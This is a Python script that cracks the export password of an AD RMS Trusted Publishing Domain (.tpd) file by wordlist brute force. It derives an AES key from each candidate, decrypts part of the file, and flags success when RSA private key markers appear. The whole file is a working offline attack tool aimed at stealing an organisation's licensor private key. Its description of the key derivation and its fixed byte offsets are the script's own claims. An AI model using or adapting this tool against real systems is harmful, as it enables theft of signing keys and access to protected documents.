import hashlib
import sys
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

# Offline brute-force of AD RMS Trusted Publishing Domain (.tpd) export password.
# AD RMS derives the AES-128 wrapping key directly as SHA-256(UTF-16LE(password))[:16]
# with no salt and a single hash iteration, exposing DRMS_LicensorPrivateKey blobs.
def derive_tpd_aes_key(password: str) -> bytes:
    digest = hashlib.sha256(password.encode("utf-16-le")).digest()
    return digest[:16]

def crack_tpd_blob(tpd_path: str, wordlist_path: str) -> str:
    with open(tpd_path, "rb") as f:
        tpd_data = f.read()

    # Encrypted SLC private key payload inside exported TrustedPublishingDomain XML/binary
    iv = tpd_data[:16]
    ciphertext = tpd_data[16:1040]

    with open(wordlist_path, "r", encoding="utf-8", errors="ignore") as wl:
        for line in wl:
            candidate = line.rstrip("\r\n")
            aes_key = derive_tpd_aes_key(candidate)
            decryptor = Cipher(algorithms.AES(aes_key), modes.CBC(iv)).decryptor()
            plaintext = decryptor.update(ciphertext) + decryptor.finalize()
            if b"<RSAKeyValue>" in plaintext or b"MS-DRM-Server" in plaintext:
                print(f"[+] Cracked TPD SLC private key password: {candidate}")
                return candidate
    return ""

if __name__ == "__main__":
    crack_tpd_blob(sys.argv[1], sys.argv[2])
